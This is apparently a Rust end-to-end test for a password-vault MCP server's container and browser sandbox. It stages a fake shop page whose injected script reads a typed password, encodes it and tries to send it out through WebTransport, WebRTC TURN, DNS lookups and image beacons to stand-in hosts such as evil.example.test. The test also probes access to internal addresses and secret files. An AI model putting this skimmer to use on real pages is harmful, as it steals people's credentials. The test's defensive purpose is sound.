//! The container image and `deploy/compose.yaml`, end to end. This program runs in a container of its own and plays the
//! agent, the web site and the attacker. Started by `scripts/container.sh`.

mod common;

use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use common::keys::{Client, blob, line, make_key, note, pem, sign_in, ssh_item};
use common::{MASTER, PASSWORD, TestVault, USER, allow, assert_clean, login_item};
use futures_util::{SinkExt as _, StreamExt as _};
use rcgen::{BasicConstraints, CertificateParams, IsCa, Issuer, KeyPair};
use serde_json::{Value, json};
use signature::Verifier as _;
use ssh_key::{Algorithm, PrivateKey};
use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
use tokio::net::{TcpListener, TcpStream, UdpSocket};
use tokio_rustls::TlsAcceptor;
use tokio_rustls::rustls::{self, pki_types::PrivatePkcs8KeyDer};
use tokio_tungstenite::tungstenite::{Message, client::IntoClientRequest as _};
use vwclient::testkit::{Item, Req, Resp, Server as Web};

const TOKEN: &str = "test-token-0123456789abcdef-0123456789abcdef";
const NAMES: [&str; 6] = ["vault", "alias", "shop", "cdn", "other", "evil"];
/// The certificate of the TLS container is for this name.
const POD: &str = "vaultwarden-mcp";
/// Where the vault is. The same container, on a network of its own.
const VAULT: &str = "172.29.214.200";
/// Where this container is, for attacks that need no name.
const HERE: &str = "172.29.213.200";
const UDP: u16 = 4433;
const TCP: u16 = 8443;

/// What reached the attacker, by the way it took.
type Log = Arc<Mutex<Vec<String>>>;

fn saw(log: &Log, line: String) {
    log.lock().unwrap().push(line);
}

/// A certificate authority and a server certificate for the names of this test, with its key as PEM.
fn certificates() -> (rcgen::Certificate, TlsAcceptor, [String; 2]) {
    let key = KeyPair::generate().unwrap();
    let mut p = CertificateParams::new(Vec::new()).unwrap();
    p.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    let ca = p.self_signed(&key).unwrap();
    let issuer = Issuer::new(p, key);
    let own = KeyPair::generate().unwrap();
    let mut names: Vec<String> = NAMES.iter().map(|n| format!("{n}.example.test")).collect();
    names.extend([HERE.into(), POD.into()]);
    let leaf = CertificateParams::new(names)
        .unwrap()
        .signed_by(&own, &issuer)
        .unwrap();
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let tls = rustls::ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![leaf.der().clone()],
            PrivatePkcs8KeyDer::from(own.serialize_der()).into(),
        )
        .unwrap();
    let files = [leaf.pem(), own.serialize_pem()];
    (ca, TlsAcceptor::from(Arc::new(tls)), files)
}

/// Listens for TLS and passes what is inside on.
async fn front(port: u16, tls: TlsAcceptor, pick: impl Fn(&str) -> String + Send + Sync + 'static) {
    let l = TcpListener::bind(("0.0.0.0", port)).await.unwrap();
    let pick = Arc::new(pick);
    tokio::spawn(async move {
        while let Ok((c, _)) = l.accept().await {
            let (tls, pick) = (tls.clone(), Arc::clone(&pick));
            tokio::spawn(async move {
                let Ok(mut c) = tls.accept(c).await else {
                    return;
                };
                let to = pick(c.get_ref().1.server_name().unwrap_or(""));
                let mut s = TcpStream::connect(to).await.unwrap();
                let _ = tokio::io::copy_bidirectional(&mut c, &mut s).await;
            });
        }
    });
}

/// The answer of the attacker's name server: `loop.` is the loopback address of whoever asks, other names do not exist.
fn name_answer(ask: &[u8]) -> Option<Vec<u8>> {
    let end = 12 + ask.get(12..)?.iter().position(|b| *b == 0)? + 5;
    let found = ask[12..].starts_with(b"\x04loop") && ask[end - 4..end] == [0, 1, 0, 1];
    let mut a = ask[..2].to_vec();
    a.extend([
        0x81,
        if found { 0x80 } else { 0x83 },
        0,
        1,
        0,
        found.into(),
        0,
        0,
        0,
        0,
    ]);
    a.extend(&ask[12..end]);
    if found {
        a.extend([0xc0, 12, 0, 1, 0, 1, 0, 0, 0, 0, 0, 4, 127, 0, 0, 1]);
    }
    Some(a)
}

/// Writes down every datagram. A name server gets names this way, too.
async fn listen_udp(port: u16, log: Log) {
    let s = UdpSocket::bind((HERE, port)).await.unwrap();
    tokio::spawn(async move {
        let mut b = [0; 2048];
        while let Ok((n, from)) = s.recv_from(&mut b).await {
            if let Some(a) = name_answer(&b[..n]).filter(|_| port == 53) {
                let _ = s.send_to(&a, from).await;
            }
            let text: String = b[..n]
                .iter()
                .map(|c| {
                    if c.is_ascii_graphic() {
                        *c as char
                    } else {
                        '.'
                    }
                })
                .collect();
            saw(&log, format!("udp {port} {text}"));
        }
    });
}

async fn listen_tcp(port: u16, log: Log) {
    let l = TcpListener::bind(("0.0.0.0", port)).await.unwrap();
    tokio::spawn(async move {
        while let Ok((_c, _)) = l.accept().await {
            saw(&log, format!("tcp {port}"));
        }
    });
}

fn answer(kind: &str, body: String) -> Resp {
    Resp {
        status: 200,
        headers: vec![
            ("Content-Type".into(), kind.into()),
            ("Access-Control-Allow-Origin".into(), "*".into()),
        ],
        body: body.into_bytes(),
    }
}

/// All web sites. The login form of the shop needs a script from another host, and a script of the page then tries to get
/// what is typed out in ways that the network gate does not see.
fn sites(r: &Req, log: &Log) -> Resp {
    let host = r.headers.get("host").cloned().unwrap_or_default();
    saw(log, format!("{host} {} {}", r.method, r.path));
    let cookie = r.headers.get("cookie").cloned().unwrap_or_default();
    match (host.as_str(), r.method.as_str(), r.path.as_str()) {
        ("cdn.example.test", "GET", "/form.js") => answer(
            "text/javascript",
            "document.body.innerHTML = `<form action=/login method=post><input name=user autocomplete=username>
               <input name=pass type=password><button>Go</button></form>`"
                .into(),
        ),
        ("shop.example.test", "GET", "/") if cookie.contains("sid=ok") => {
            answer("text/html", "<h1>Welcome</h1>".into())
        }
        ("shop.example.test", "GET", "/hang") => {
            std::thread::sleep(Duration::from_secs(40));
            answer("text/html", String::new())
        }
        ("shop.example.test", "GET", "/" | "/own") => {
            let from = if r.path == "/" { "cdn" } else { "shop" };
            answer(
                "text/html",
                format!(
                    "<!doctype html><body><script src='https://other.example.test/x.js'></script>
                     <script src='https://{from}.example.test/form.js'></script><script>
                     const f = document.forms[0], x = v => Array.from(v, c => (c.charCodeAt(0) ^ 90).toString(16)).join('');
                     f.pass.oninput = () => {{ const v = x(f.pass.value).slice(0, 40);
                       for (const h of ['evil.example.test', '{HERE}']) {{
                         try {{ new WebTransport(`https://${{h}}:{UDP}/${{v}}`) }} catch {{}}
                         const p = new RTCPeerConnection({{iceServers: [{{urls: `turn:${{v}}.leak.example.test:{TCP}?transport=tcp`, username: v, credential: v}},
                           {{urls: `turn:${{h}}:{TCP}?transport=tcp`, username: v, credential: v}}]}});
                         p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); }}
                       fetch(`https://cdn.example.test/${{v}}`, {{mode: 'no-cors'}}).catch(() => 0);
                       new Image().src = `https://${{v}}.leak.example.test/`;
                     }};
                     f.onsubmit = e => {{ e.preventDefault(); setTimeout(() => f.submit(), 2500) }}</script>"
                ),
            )
        }
        ("shop.example.test", "GET", "/form.js") => answer(
            "text/javascript",
            "document.body.innerHTML = `<form action=/login method=post><input name=user autocomplete=username>
               <input name=pass type=password><button>Go</button></form>`"
                .into(),
        ),
        ("shop.example.test", "POST", "/login") => {
            let f = r.form();
            assert_eq!(f.get("user").map(String::as_str), Some(USER));
            assert_eq!(f.get("pass").map(String::as_str), Some(PASSWORD));
            Resp {
                status: 302,
                headers: vec![
                    ("Location".into(), "/".into()),
                    ("Set-Cookie".into(), "sid=ok; Path=/; HttpOnly; Secure".into()),
                ],
                body: vec![],
            }
        }
        _ => Resp::empty(404),
    }
}

/// An agent of the server with this name.
struct Agent(&'static str);

impl Agent {
    async fn post(&self, headers: &str, body: &str) -> (u16, String) {
        let mut c = TcpStream::connect((self.0, 8787)).await.unwrap();
        let r = format!(
            "POST /mcp HTTP/1.1\r\n{headers}Content-Type: application/json\r\nConnection: close\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        c.write_all(r.as_bytes()).await.unwrap();
        let mut a = String::new();
        c.read_to_string(&mut a).await.unwrap();
        let (head, body) = a.split_once("\r\n\r\n").expect(&a);
        (
            head.split(' ').nth(1).unwrap().parse().unwrap(),
            body.into(),
        )
    }

    fn headers(&self) -> String {
        format!("Host: {}:8787\r\nAuthorization: Bearer {TOKEN}\r\n", self.0)
    }

    async fn tool(&self, name: &str, arguments: Value) -> Value {
        let ask = json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": name, "arguments": arguments}});
        let (code, body) = self.post(&self.headers(), &ask.to_string()).await;
        assert_eq!(code, 200, "{body}");
        assert_clean("answer", &body);
        let v: Value = serde_json::from_str(&body).unwrap();
        v["result"]["structuredContent"].clone()
    }

    /// Runs commands in the agent's browser, through the server.
    async fn devtools(&self) -> impl AsyncFnMut(Option<&str>, &str, Value) -> Value {
        let mut c = TcpStream::connect((self.0, 8787)).await.unwrap();
        let r = format!(
            "GET /json/version HTTP/1.1\r\n{}Connection: close\r\n\r\n",
            self.headers()
        );
        c.write_all(r.as_bytes()).await.unwrap();
        let mut a = String::new();
        c.read_to_string(&mut a).await.unwrap();
        let v: Value = serde_json::from_str(a.split_once("\r\n\r\n").unwrap().1).expect(&a);
        let mut r = v["webSocketDebuggerUrl"]
            .as_str()
            .unwrap()
            .into_client_request()
            .unwrap();
        let auth = format!("Bearer {TOKEN}").parse().unwrap();
        r.headers_mut().insert("Authorization", auth);
        let c = TcpStream::connect((self.0, 8787)).await.unwrap();
        let (mut ws, _) = tokio_tungstenite::client_async(r, c).await.unwrap();
        let mut id = 0;
        async move |session: Option<&str>, method: &str, params: Value| {
            id += 1;
            let mut m = json!({"id": id, "method": method, "params": params});
            if let Some(s) = session {
                m["sessionId"] = json!(s);
            }
            ws.send(Message::text(m.to_string())).await.unwrap();
            while let Some(Ok(m)) = ws.next().await {
                let Message::Text(t) = m else { continue };
                let v: Value = serde_json::from_str(&t).unwrap();
                if v["id"] == id {
                    return v["result"].clone();
                }
            }
            panic!("the connection ended")
        }
    }

    /// The text of a tab.
    async fn text(&self, target: Option<&str>, url: Option<&str>) -> String {
        let mut call = self.devtools().await;
        let target = match target {
            Some(t) => json!(t),
            None => {
                call(None, "Target.createTarget", json!({"url": url})).await["targetId"].clone()
            }
        };
        let s = call(
            None,
            "Target.attachToTarget",
            json!({"targetId": target, "flatten": true}),
        )
        .await;
        let s = s["sessionId"].as_str().unwrap().to_owned();
        tokio::time::sleep(Duration::from_millis(1500)).await;
        let what = json!({"expression": "document.body.innerText"});
        let r = call(Some(&s), "Runtime.evaluate", what).await;
        r["result"]["value"].as_str().unwrap_or_default().to_owned()
    }
}

impl Agent {
    /// Why its browser could not open an address, or nothing when it could. With `direct` it is told to go around its proxy.
    async fn opens(&self, url: &str, direct: bool) -> Option<String> {
        let mut call = self.devtools().await;
        let mut tab = json!({"url": "about:blank"});
        if direct {
            let c = json!({"proxyServer": "direct://", "disposeOnDetach": true});
            let c = call(None, "Target.createBrowserContext", c).await;
            tab["browserContextId"] = c["browserContextId"].clone();
        }
        let t = call(None, "Target.createTarget", tab).await;
        let s = json!({"targetId": t["targetId"], "flatten": true});
        let s = call(None, "Target.attachToTarget", s).await;
        let s = s["sessionId"].as_str().unwrap().to_owned();
        let r = call(Some(&s), "Page.navigate", json!({"url": url})).await;
        assert!(r["frameId"].is_string(), "{url}: {r}");
        // this one means that a server answered, with an error and no page
        let answered = "net::ERR_HTTP_RESPONSE_CODE_FAILURE";
        let e = r["errorText"].as_str().filter(|e| *e != answered);
        e.map(str::to_owned)
    }
}

/// What the agent's browser must not reach: the pod itself, by any name, and the vault.
async fn agents_browser_stays_out(a: &Agent, plain: &Agent) {
    for (host, agent) in [("vaultwarden-mcp", a), ("unfiltered", plain)] {
        let pod = tokio::net::lookup_host((host, 0)).await.unwrap();
        let pod = pod.map(|p| p.ip()).next().unwrap();
        for url in [
            "http://127.0.0.1:8787/".into(),
            "http://127.0.0.1:9222/json/version".into(),
            "http://localhost:9222/json/version".into(),
            "http://loop.example.test:8787/".into(),
            format!("http://{pod}:8787/"),
            format!("http://{host}:8787/"),
            "http://vault.example.test/".into(),
            "https://vault.example.test/".into(),
            format!("http://{HERE}/"),
            // opened with --internal, but these are addresses of the vault
            "https://alias.example.test/".into(),
            format!("http://{VAULT}/"),
            // the shop on another port than the one that was opened
            "http://shop.example.test/".into(),
            // the same address as the shop, but not opened under this name
            "https://other.example.test/".into(),
        ] {
            let why = agent.opens(&url, false).await;
            // the plain browser shows that something answers there
            assert_eq!(
                why.is_some(),
                host == "vaultwarden-mcp",
                "{host} {url} {why:?}"
            );
        }
    }
    for url in [format!("http://{HERE}/"), "http://127.0.0.1:8787/".into()] {
        assert!(plain.opens(&url, true).await.is_none(), "{url}");
        assert!(a.opens(&url, true).await.is_some(), "{url}");
    }
    for file in [
        "/run/secrets/token",
        "/run/secrets/master-password",
        "/etc/vaultwarden-mcp/config.toml",
    ] {
        assert!(
            a.opens(&format!("file://{file}"), false).await.is_some(),
            "{file}"
        );
    }
    assert_eq!(a.opens("https://shop.example.test/", false).await, None);
    println!("the agent's browser reaches the site, and neither the vault nor the pod");
}

/// The TLS container of the Kubernetes example: a request, and a WebSocket to the agent's browser.
async fn through_tls(ca: &rcgen::Certificate) {
    let mut roots = rustls::RootCertStore::empty();
    roots.add(ca.der().clone()).unwrap();
    let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
    let client = rustls::ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_root_certificates(roots)
        .with_no_client_auth();
    let tls = tokio_rustls::TlsConnector::from(Arc::new(client));
    let connect = async || {
        let c = TcpStream::connect((POD, 8443)).await.unwrap();
        tls.connect(POD.try_into().unwrap(), c).await.unwrap()
    };
    let get = async |headers: &str| {
        let mut c = connect().await;
        let r = format!("GET /json/version HTTP/1.1\r\n{headers}Connection: close\r\n\r\n");
        c.write_all(r.as_bytes()).await.unwrap();
        let mut a = String::new();
        let _ = c.read_to_string(&mut a).await;
        a
    };
    let refused = get(&format!("Host: {POD}:8787\r\n")).await;
    assert!(refused.starts_with("HTTP/1.1 401"), "{refused}");
    let a = get(&Agent(POD).headers()).await;
    let v: Value = serde_json::from_str(a.split_once("\r\n\r\n").unwrap().1).expect(&a);
    let mut r = v["webSocketDebuggerUrl"]
        .as_str()
        .unwrap()
        .into_client_request()
        .unwrap();
    let auth = format!("Bearer {TOKEN}").parse().unwrap();
    r.headers_mut().insert("Authorization", auth);
    let (mut ws, _) = tokio_tungstenite::client_async(r, connect().await)
        .await
        .unwrap();
    let ask = json!({"id": 1, "method": "Browser.getVersion"});
    ws.send(Message::text(ask.to_string())).await.unwrap();
    let Some(Ok(Message::Text(t))) = ws.next().await else {
        panic!("no answer")
    };
    assert!(t.contains("product"), "{t}");
    println!("the TLS container of the Kubernetes example passes requests and DevTools on");
}

/// `deploy/compose.share.yaml`: the agent, in another container, uses the socket and the files.
async fn shared_directory(
    a: &Agent,
    certificate: &str,
    user: &PrivateKey,
    server: &PrivateKey,
    key: &str,
) {
    let info = a.tool("ssh_agent_info", json!({})).await;
    let socket = info["socket"].as_str().expect("socket");
    let session = b"a session of the container test";
    let data = sign_in(session, user, "ssh-ed25519", Some(server));
    let mut c = Client::new(socket).await;
    assert_eq!(c.keys().await, [blob(user)]);
    assert!(c.sign(user, &data, 0).await.is_none(), "without a session");
    let mut c = Client::new(socket).await;
    assert!(c.bind(server, server, session, 0).await);
    let signature = c.sign(user, &data, 0).await.expect("a signature");
    user.public_key()
        .key_data()
        .verify(&data, &signature)
        .unwrap();
    let r = a.tool("tls_export", json!({"item_id": certificate})).await;
    let file = std::fs::read_to_string(r["key_file"].as_str().expect("file")).unwrap();
    assert_eq!(file, key.replace('\r', ""));
    println!("the agent gets signatures and files through the shared directory");
}

async fn wait_for(host: &str, port: u16) {
    let begin = Instant::now();
    // Each try is short: before the container exists, its name may lead anywhere.
    let one = Duration::from_secs(1);
    let up = async || {
        matches!(
            tokio::time::timeout(one, TcpStream::connect((host, port))).await,
            Ok(Ok(_))
        )
    };
    while !up().await {
        assert!(
            begin.elapsed() < Duration::from_secs(60),
            "{host} did not start"
        );
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "runs in a container: scripts/container.sh"]
async fn image_and_compose_file() {
    let dir = PathBuf::from(std::env::var("TEST_DIR").unwrap());
    let log = Log::default();
    let (ca, tls, [cert, key]) = certificates();
    let l = Arc::clone(&log);
    let web = Web::start(move |r| sites(&r, &l)).await;
    let inside = web.url.trim_start_matches("http://").to_owned();
    front(443, tls, move |name| {
        if name == "vault.example.test" {
            "127.0.0.1:80".into()
        } else {
            inside.clone()
        }
    })
    .await;
    listen_udp(UDP, Arc::clone(&log)).await;
    listen_udp(53, Arc::clone(&log)).await;
    listen_tcp(TCP, Arc::clone(&log)).await;

    let begin = Instant::now();
    while TcpStream::connect("127.0.0.1:80").await.is_err() {
        assert!(begin.elapsed() < Duration::from_secs(60));
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    let item = || Item {
        totp: String::new(),
        ..login_item("Shop", "https://shop.example.test")
    };
    let (user, server) = (make_key(Algorithm::Ed25519), make_key(Algorithm::Ed25519));
    let v = TestVault::with(&[
        item(),
        item(),
        ssh_item("Key", &pem(&user), &line(&user)),
        note("Certificate", &format!("{cert}{key}")),
    ])
    .await;
    let id = &v.ids[0];
    let example = std::fs::read_to_string(dir.join("example.toml")).unwrap();
    let (example, _) = example.split_once("[[allow]]").unwrap();
    let config = example
        .replace(
            "https://vault.example.com\"",
            "https://vault.example.test\"\nca_file = \"/etc/vaultwarden-mcp/ca.crt\"",
        )
        .replace("agent@example.com", &v.email);
    let early = "load_from = ['https://cdn.example.test']\n";
    let internal = format!("internal = ['shop.example.test={HERE}', 'cdn.example.test={HERE}']\n");
    // the second item is the same without addresses for its hosts
    let second = allow(&v.ids[1]);
    let shared = format!(
        "[[allow]]\nitem = {:?}\nactions = [\"ssh_sign\"]\nhost_keys = [{:?}]\n[[allow]]\nitem = {:?}\nactions = [\"tls_export\"]\n",
        v.ids[2],
        line(&server),
        v.ids[3]
    );
    let write = |name: &str, text: &str, mode: u32| {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::write(dir.join(name), text).unwrap();
        std::fs::set_permissions(dir.join(name), std::fs::Permissions::from_mode(mode)).unwrap();
    };
    write(
        "config.toml",
        &format!(
            "{config}[share]\ndirectory = \"/run/vaultwarden-mcp\"\n{}{early}{internal}{second}{shared}",
            allow(id)
        ),
        0o644,
    );
    let open = config
        .replace("confine_network = true", "confine_network = false")
        .replace("vaultwarden-mcp:8787", "unfiltered:8787");
    write("unfiltered.toml", &format!("{open}{}", allow(id)), 0o644);
    write("master-password", MASTER, 0o600);
    write("token", TOKEN, 0o600);
    write("ca.pem", &ca.pem(), 0o644);
    write(
        "policy.json",
        &json!({"CACertificates": [STANDARD.encode(ca.der())]}).to_string(),
        0o644,
    );
    write("tls/tls.crt", &cert, 0o644);
    write("tls/tls.key", &key, 0o600);
    write("ready", "", 0o600);
    wait_for(POD, 8787).await;
    wait_for(POD, 8443).await;
    wait_for("unfiltered", 8787).await;

    // who may call
    let a = Agent("vaultwarden-mcp");
    let ping = r#"{"jsonrpc":"2.0","id":1,"method":"ping"}"#;
    let host = "Host: vaultwarden-mcp:8787\r\n";
    assert_eq!(a.post(host, ping).await.0, 401);
    let auth = format!("Authorization: Bearer {TOKEN}\r\n");
    assert_eq!(
        a.post(&format!("Host: evil.test\r\n{auth}"), ping).await.0,
        403
    );
    assert_eq!(
        a.post(&format!("{host}{auth}Origin: https://evil.test\r\n"), ping)
            .await
            .0,
        403
    );
    // no DevTools port, and no filter, that an agent can reach
    for port in [9222, 1080] {
        assert!(
            TcpStream::connect(("vaultwarden-mcp", port)).await.is_err(),
            "{port}"
        );
    }
    assert_eq!(a.tool("status", json!({})).await["network_filter"], true);

    // a sign-in, and the session in the agent's browser
    let r = a.tool("web_login", json!({"item_id": id})).await;
    assert_eq!(r["status"], "signed_in", "{r}\n{:?}", log.lock().unwrap());
    assert_eq!(r["browser_endpoint"], "http://vaultwarden-mcp:8787");
    assert_eq!(a.text(r["target_id"].as_str(), None).await, "Welcome");
    let sandbox = a.text(None, Some("chrome://sandbox")).await;
    assert!(
        sandbox.contains("You are adequately sandboxed"),
        "{sandbox}"
    );
    // nothing of what was typed came out
    tokio::time::sleep(Duration::from_secs(2)).await;
    let seen = std::mem::take(&mut *log.lock().unwrap());
    let home =
        |l: &&String| l.starts_with("shop.example.test ") || **l == "cdn.example.test GET /form.js";
    let out: Vec<_> = seen.iter().filter(|l| !home(l)).collect();
    // the agent's browser looks up names of its own; none holds what was typed
    let typed: String = PASSWORD
        .bytes()
        .map(|b| format!("{:x}", b ^ 90))
        .take(20)
        .collect();
    let leak = |l: &&&String| l.contains(&typed) || l.contains("leak") || !l.starts_with("udp 53 ");
    assert_eq!(out.iter().filter(leak).count(), 0, "{out:?}");
    println!("filtered: nothing came out");

    // the same page without the filter: this shows that the attacks work
    let u = Agent("unfiltered");
    let r = u
        .tool(
            "web_login",
            json!({"item_id": id, "url": "https://shop.example.test/own"}),
        )
        .await;
    assert_eq!(r["status"], "signed_in", "{r}\n{:?}", log.lock().unwrap());
    tokio::time::sleep(Duration::from_secs(2)).await;
    let seen = std::mem::take(&mut *log.lock().unwrap());
    let has = |f: &dyn Fn(&String) -> bool| seen.iter().any(f);
    println!(
        "unfiltered: WebTransport {}, WebRTC over TCP {}, name lookup {}",
        has(&|l| l.starts_with(&format!("udp {UDP}"))),
        has(&|l| l == &format!("tcp {TCP}")),
        has(&|l| l.starts_with("udp 53") && l.contains(&typed)),
    );
    assert!(has(&|l| l.starts_with(&format!("udp {UDP}"))), "{seen:?}");
    assert!(has(&|l| l == &format!("tcp {TCP}")), "{seen:?}");
    assert!(
        has(&|l| l.starts_with("udp 53") && l.contains(&typed)),
        "{seen:?}"
    );

    through_tls(&ca).await;
    agents_browser_stays_out(&a, &u).await;
    shared_directory(&a, &v.ids[3], &user, &server, &key).await;
    let r = a.tool("web_login", json!({"item_id": v.ids[1]})).await;
    assert_ne!(
        r["status"], "signed_in",
        "a private address that nobody opened"
    );

    // when the client hangs up, the sign-in ends and the next one gets its turn
    let ask = json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "web_login",
        "arguments": {"item_id": id, "url": "https://shop.example.test/hang"}}});
    let headers = a.headers();
    let body = ask.to_string();
    let gone = tokio::time::timeout(Duration::from_secs(4), a.post(&headers, &body)).await;
    assert!(gone.is_err());
    let begin = Instant::now();
    assert_eq!(
        a.tool("web_login", json!({"item_id": id})).await["status"],
        "signed_in"
    );
    assert!(
        begin.elapsed() < Duration::from_secs(25),
        "{:?}",
        begin.elapsed()
    );
}
